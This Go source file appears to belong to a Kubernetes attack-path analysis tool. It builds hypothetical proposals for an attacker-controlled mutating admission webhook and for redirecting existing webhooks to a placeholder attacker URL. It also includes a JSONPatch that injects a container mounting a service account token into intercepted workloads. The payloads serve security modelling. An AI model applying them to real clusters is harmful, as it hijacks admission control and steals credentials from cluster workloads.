package facts

import (
	"regexp"
	"strconv"
	"strings"

	"github.com/kubeseek-project/kubeseek/contracts/observation"
	"github.com/kubeseek-project/kubeseek/contracts/wire"
)

// InjectedContainer names the container an attacker-controlled mutating
// webhook adds to an intercepted Pod. Execution candidates of a
// mutated request run as this container.
const InjectedContainer = "kubeseek-injected"

// AttackerWebhookURL is the placeholder endpoint a webhook configuration
// patch points to. Its existence and reachability are never derived
// from it: webhook.controlled judges the backend separately.
const AttackerWebhookURL = "https://kubeseek.invalid/attacker-webhook"

func init() {
	generators["control_webhook"] = controlWebhook
	generators["create_admission_webhook"] = createAdmissionWebhook
	byFingerprint["mutate_admission_request"] = mutateAdmissionRequest
}

// Names of the webhook configuration an KubeSeek-066..069 step creates.
const (
	CreatedWebhookConfiguration = "kubeseek-webhook"
	CreatedWebhookName          = "kubeseek.attacker.invalid"
)

// createAdmissionWebhook (KubeSeek-066..069): a new
// MutatingWebhookConfiguration whose one webhook intercepts every workload
// create and update (core Pods, apps and batch workloads, any scope and
// namespace) and calls an attacker endpoint trusted through an attacker CA
// bundle. failurePolicy Ignore keeps other requests working while the
// backend is away; sideEffects None and admissionReviewVersions v1 make
// the object valid. The target only places the proposal: the
// configuration is cluster-scoped.
func createAdmissionWebhook(env *Env, target map[string]any) Result {
	cid := env.Ctx.Snapshot.ClusterID
	hook := map[string]any{
		"name": CreatedWebhookName, "admissionReviewVersions": []any{"v1"}, "sideEffects": "None",
		"failurePolicy": "Ignore", "matchPolicy": "Equivalent", "reinvocationPolicy": "IfNeeded", "timeoutSeconds": wire.NewInt(10),
		"namespaceSelector": map[string]any{}, "objectSelector": map[string]any{},
		"clientConfig": map[string]any{"url": AttackerWebhookURL, "caBundle": "a3ViZXNlZWstYXR0YWNrZXItY2E="},
		"rules": []any{
			map[string]any{"operations": []any{"CREATE", "UPDATE"}, "apiGroups": []any{""}, "apiVersions": []any{"v1"},
				"resources": []any{"pods", "replicationcontrollers"}, "scope": "*"},
			map[string]any{"operations": []any{"CREATE", "UPDATE"}, "apiGroups": []any{"apps"}, "apiVersions": []any{"v1"},
				"resources": []any{"deployments", "daemonsets", "statefulsets", "replicasets"}, "scope": "*"},
			map[string]any{"operations": []any{"CREATE", "UPDATE"}, "apiGroups": []any{"batch"}, "apiVersions": []any{"v1"},
				"resources": []any{"jobs", "cronjobs"}, "scope": "*"},
		},
	}
	cfgRef := map[string]any{"cluster_id": cid, "apiVersion": "admissionregistration.k8s.io/v1", "kind": "MutatingWebhookConfiguration",
		"namespace": "", "name": CreatedWebhookConfiguration, "uid": ""}
	return Complete(map[string]any{
		"action": "create_admission_webhook", "target_ref": target, "system": "kubernetes-api", "operation": "create_admission_webhook",
		"api_group": "admissionregistration.k8s.io", "api_version": "v1", "resource": "mutatingwebhookconfigurations", "subresource": "",
		"verb": "create", "name": CreatedWebhookConfiguration, "namespace": "",
		"body": map[string]any{"apiVersion": "admissionregistration.k8s.io/v1", "kind": "MutatingWebhookConfiguration",
			"metadata": map[string]any{"name": CreatedWebhookConfiguration}, "webhooks": []any{hook}},
		// the webhook as facts.admission_webhooks lists one (the later
		// mutation step reads it)
		"webhook": map[string]any{"resource_ref": cfgRef, "configuration_ref": cfgRef, "name": CreatedWebhookName,
			"mutating": true, "attacker_defined": true, "hypothetical": true},
		"user_agent": "kubeseek-proposal",
	})
}

// byFingerprint generators build proposals for one request, named by the
// request_fingerprint filter instead of a target_ref.
var byFingerprint = map[string]func(env *Env, fingerprint string) Result{}

// controlWebhook: the ways to control the webhooks of an observed
// Validating/MutatingWebhookConfiguration, one proposal per webhook and
// branch (model-plan webhook_control_alternatives):
//   - CONFIG: a patch of the configuration that points the webhook's
//     clientConfig to an attacker endpoint with an attacker CA bundle;
//   - BACKEND: control of the Service backend the webhook already calls
//     (clientConfig.service only; a URL backend has no in-cluster location).
func controlWebhook(env *Env, target map[string]any) Result {
	cfg, known := findInState(env, target)
	if cfg == nil {
		kind := strOf(target["kind"])
		if known && kind != "" {
			return Complete()
		}
		return Incomplete("INPUT_MISSING", "webhook_configuration_not_observed")
	}
	resource := "validatingwebhookconfigurations"
	if cfg.Ref.Kind == "MutatingWebhookConfiguration" {
		resource = "mutatingwebhookconfigurations"
	}
	var rows []map[string]any
	hooks, _ := get(cfg.Properties, "webhooks").([]any)
	for _, h := range hooks {
		hm, _ := h.(map[string]any)
		name := strOf(hm["name"])
		if name == "" {
			continue
		}
		rows = append(rows, map[string]any{
			"action": "control_webhook", "target_ref": target, "branch": "CONFIG", "webhook_name": name,
			"system": "kubernetes-api", "operation": "patch_webhook_client_config",
			"api_group": "admissionregistration.k8s.io", "api_version": "v1", "resource": resource, "subresource": "",
			"verb": "patch", "name": cfg.Ref.Name, "namespace": "",
			// strategic merge on webhooks (merge key name): only clientConfig
			// changes. clientConfig takes exactly one of url and service, so
			// the existing service reference is removed (null) — keeping it
			// next to the url fails validation
			"body": map[string]any{"webhooks": []any{map[string]any{"name": name, "clientConfig": map[string]any{
				"url": AttackerWebhookURL, "caBundle": "a3ViZXNlZWstYXR0YWNrZXItY2E=", "service": nil}}}},
			"patch_type": "application/strategic-merge-patch+json",
			"user_agent": "kubeseek-proposal",
		})
		if svc, ok := get(hm, "clientConfig", "service").(map[string]any); ok {
			rows = append(rows, map[string]any{
				"action": "control_webhook", "target_ref": target, "branch": "BACKEND", "webhook_name": name,
				"system": "webhook-backend", "operation": "control_webhook_backend",
				"api_group": "", "resource": "", "subresource": "", "verb": "", "name": cfg.Ref.Name, "namespace": "",
				"body":       map[string]any{"webhook": name, "service": svc},
				"user_agent": "kubeseek-proposal",
			})
		}
	}
	return Complete(rows...)
}

// mutateAdmissionRequest: the JSONPatch response an attacker-controlled
// mutating webhook returns for an intercepted workload request: add a
// container (and the projected ServiceAccount token volume it mounts, as in
// the attacker's own pod spec) to the pod spec the request creates. The
// container is restricted-compatible, so Pod Security never rejects it for
// its own fields.
func mutateAdmissionRequest(env *Env, fp string) Result {
	reqs := Produce(env, "context.workload_requests")
	var req map[string]any
	for _, r := range reqs.Rows {
		if strOf(r["fingerprint"]) == fp {
			req = r
		}
	}
	if req == nil {
		return Incomplete("INPUT_MISSING", "intercepted_request_not_found")
	}
	body, _ := req["body"].(map[string]any)
	base := podSpecPointer(strOf(req["resource"]))
	if base == "" || body == nil {
		return Complete() // not a workload request: nothing to inject into
	}
	spec, _ := getPointer(body, base).(map[string]any)
	if spec == nil {
		return Complete()
	}
	container := map[string]any{
		"name": InjectedContainer, "image": AttackerImage,
		"securityContext": map[string]any{"allowPrivilegeEscalation": false, "runAsNonRoot": true, "runAsUser": wire.NewInt(65534),
			"capabilities": map[string]any{"drop": []any{"ALL"}}, "seccompProfile": map[string]any{"type": "RuntimeDefault"}},
		"volumeMounts": []any{map[string]any{"name": InjectedContainer + "-token", "mountPath": "/var/run/secrets/kubernetes.io/serviceaccount", "readOnly": true}},
	}
	volume := map[string]any{"name": InjectedContainer + "-token", "projected": map[string]any{"sources": []any{
		map[string]any{"serviceAccountToken": map[string]any{"path": "token", "expirationSeconds": wire.NewInt(3607)}},
		map[string]any{"configMap": map[string]any{"name": "kube-root-ca.crt", "items": []any{map[string]any{"key": "ca.crt", "path": "ca.crt"}}}},
		map[string]any{"downwardAPI": map[string]any{"items": []any{map[string]any{"path": "namespace",
			"fieldRef": map[string]any{"apiVersion": "v1", "fieldPath": "metadata.namespace"}}}}},
	}}}
	patch := []any{map[string]any{"op": "add", "path": base + "/containers/-", "value": container}}
	if _, ok := spec["volumes"].([]any); ok {
		patch = append(patch, map[string]any{"op": "add", "path": base + "/volumes/-", "value": volume})
	} else {
		patch = append(patch, map[string]any{"op": "add", "path": base + "/volumes", "value": []any{volume}})
	}
	return Complete(map[string]any{
		"action": "mutate_admission_request", "request_fingerprint": fp, "system": "webhook-backend",
		"operation": "mutate_admission_request", "patch_type": "JSONPatch", "patch": patch,
		"injected_container": InjectedContainer, "user_agent": "kubeseek-proposal",
	})
}

// podSpecPointer is the JSON pointer of the pod spec a workload body creates.
func podSpecPointer(resource string) string {
	switch resource {
	case "pods":
		return "/spec"
	case "cronjobs":
		return "/spec/jobTemplate/spec/template/spec"
	case "deployments", "daemonsets", "statefulsets", "replicasets", "jobs", "replicationcontrollers":
		return "/spec/template/spec"
	}
	return ""
}

func getPointer(m map[string]any, p string) any {
	return get(m, strings.Split(strings.TrimPrefix(p, "/"), "/")...)
}

// controllerKindsCreatingPods: the controllers that send Pod create requests
// for their template, and the kube-controller-manager controller sending them.
var controllerKindsCreatingPods = []struct{ kind, controller string }{
	{"ReplicaSet", "replicaset-controller"}, {"DaemonSet", "daemon-set-controller"},
	{"StatefulSet", "statefulset-controller"}, {"Job", "job-controller"},
	{"ReplicationController", "replication-controller"},
}

// controllerPodRequests: the workload requests other subjects send
// later that a step without an operator can intercept. The observable lower
// bound is the Pod create requests the workload controllers send for their
// observed templates whenever they replace a Pod (deletion, eviction,
// rollout, scale-up). Users may send any other request, so the domain is
// never complete: absence of a match proves nothing.
func controllerPodRequests(env *Env) Result {
	var rows []map[string]any
	// controllers owning an observed Pod: they replace it when it goes
	owning := map[string]bool{}
	for _, p := range env.Index.Kind("Pod") {
		for _, o := range asAnyList(p.Row["owner_references"]) {
			if om, _ := o.(map[string]any); om["controller"] == true {
				owning[strOf(om["kind"])+"/"+p.Ref.Namespace+"/"+strOf(om["name"])] = true
			}
		}
	}
	for _, ck := range controllerKindsCreatingPods {
		for _, w := range env.Index.Kind(ck.kind) {
			// the inventory keeps the template at top level (WorkloadSpec)
			spec := WorkloadSpec(w)
			_, specObserved := get(w.Properties, "spec").(map[string]any)
			status, statusObserved := get(w.Properties, "status").(map[string]any)
			replicas, replicasObserved := spec["replicas"]
			var active bool
			switch {
			case replicasObserved:
				active = !isZero(replicas) // a scaled-down controller creates no Pods
			case ck.kind == "Job" && statusObserved:
				active = status["completionTime"] == nil
			case specObserved && ck.kind != "Job" && ck.kind != "DaemonSet":
				active = true // replicas defaults to 1
			default:
				// neither the replica count nor the Job status is observed
				// (the inventory projection keeps only the template): an old
				// ReplicaSet scaled to zero or a finished Job sends no Pod
				// create, so only a controller owning an observed Pod is
				// known to replace one (the open domain still covers the rest)
				active = owning[ck.kind+"/"+w.Ref.Namespace+"/"+w.Ref.Name]
			}
			if !active {
				continue
			}
			tmpl, _ := spec["template"].(map[string]any)
			pspec, _ := tmpl["spec"].(map[string]any)
			if pspec == nil || templateUnknownMatters(tmpl, "") {
				continue
			}
			// the Pod the controller creates, as the controller child
			// requests build it for a workload request: its name or
			// generateName, the labels the controller adds and the owner
			// reference to the observed controller
			pod := observedControllerPod(env, w, spec)
			if pod == nil {
				continue
			}
			sa := strOf(pspec["serviceAccountName"])
			if sa == "" {
				sa = "default"
			}
			row := map[string]any{"request_id": "controller-pod-create",
				"subject": map[string]any{"kind": "WorkloadController", "controller": ck.controller,
					"basis": "KUBE_CONTROLLER_MANAGER_REPLACES_PODS"},
				"target": w.Ref.Wire(), "api_group": "", "api_version": "v1", "resource": "pods", "subresource": "",
				"verb": "create", "namespace": w.Ref.Namespace, "name": pod["name"],
				"body": pod["body"],
				"serviceaccount_ref": map[string]any{"cluster_id": env.Ctx.Snapshot.ClusterID, "apiVersion": "v1",
					"kind": "ServiceAccount", "namespace": w.Ref.Namespace, "name": sa, "uid": saUID(env, w.Ref.Namespace, sa)},
			}
			row["fingerprint"] = wire.MustDigest(row)
			rows = append(rows, row)
		}
	}
	return Incomplete("INPUT_MISSING", "future_workload_requests_open", rows...)
}

// observedControllerPod is the Pod create request ChildRequests builds for
// an observed controller (its workload object as a create request, so the
// child is built from the observed spec with the controller's UID as owner).
func observedControllerPod(env *Env, w *observation.Resource, spec map[string]any) map[string]any {
	resource := ""
	for r, k := range kindOfResource {
		if k == w.Ref.Kind {
			resource = r
		}
	}
	req := map[string]any{"verb": "create", "resource": resource, "namespace": w.Ref.Namespace, "name": w.Ref.Name,
		"body": map[string]any{"apiVersion": w.Ref.APIVersion, "kind": w.Ref.Kind,
			"metadata": map[string]any{"name": w.Ref.Name, "namespace": w.Ref.Namespace, "uid": w.Ref.UID}, "spec": spec}}
	for _, c := range ChildRequests(env, req) {
		if strOf(c["resource"]) == "pods" {
			return c
		}
	}
	return nil
}

// inertTemplateFields are the Pod template fields no admission plugin,
// scheduler or identity decision the engine models reads (a CEL policy
// reading one stays undecided on the marker): their unobserved value does
// not change whether or how the controller's Pod create is admitted.
var inertTemplateFields = []*regexp.Regexp{
	regexp.MustCompile(`^/spec/(containers|initContainers)/\d+/(env/\d+/value|command|args|terminationMessagePath|terminationMessagePolicy)$`),
	regexp.MustCompile(`^/spec/(terminationGracePeriodSeconds|enableServiceLinks)$`),
	regexp.MustCompile(`^/metadata/creationTimestamp$`),
}

// templateUnknownMatters: the template holds an unobserved part a modelled
// decision may read. The deprecated serviceAccount alias is inert only
// when serviceAccountName is observed (the API server takes the name).
func templateUnknownMatters(v any, path string) bool {
	switch x := v.(type) {
	case map[string]any:
		if markerMap(x) {
			if path == "/spec/serviceAccount" {
				return false // checked by the caller below
			}
			for _, re := range inertTemplateFields {
				if re.MatchString(path) {
					return false
				}
			}
			return true
		}
		if sa, _ := x["serviceAccount"].(map[string]any); path == "/spec" && markerMap(sa) {
			if n, ok := x["serviceAccountName"].(string); !ok || n == "" {
				return true
			}
		}
		for k, e := range x {
			if templateUnknownMatters(e, path+"/"+k) {
				return true
			}
		}
	case []any:
		for i, e := range x {
			if templateUnknownMatters(e, path+"/"+strconv.Itoa(i)) {
				return true
			}
		}
	}
	return false
}

// markerMap: the map is an unobserved-value marker (hasUnknownMarker's keys).
func markerMap(x map[string]any) bool {
	for k := range x {
		if strings.HasPrefix(k, "$kubeseek_") || strings.HasPrefix(k, "$unresolved") {
			return true
		}
	}
	return false
}

func isZero(v any) bool {
	switch x := v.(type) {
	case float64:
		return x == 0
	case int64:
		return x == 0
	case int:
		return x == 0
	}
	return string(wire.MustCanonical(v)) == "0"
}

func hasUnknownMarker(v any) bool {
	switch x := v.(type) {
	case map[string]any:
		for k, e := range x {
			if strings.HasPrefix(k, "$kubeseek_") || strings.HasPrefix(k, "$unresolved") || hasUnknownMarker(e) {
				return true
			}
		}
	case []any:
		for _, e := range x {
			if hasUnknownMarker(e) {
				return true
			}
		}
	}
	return false
}
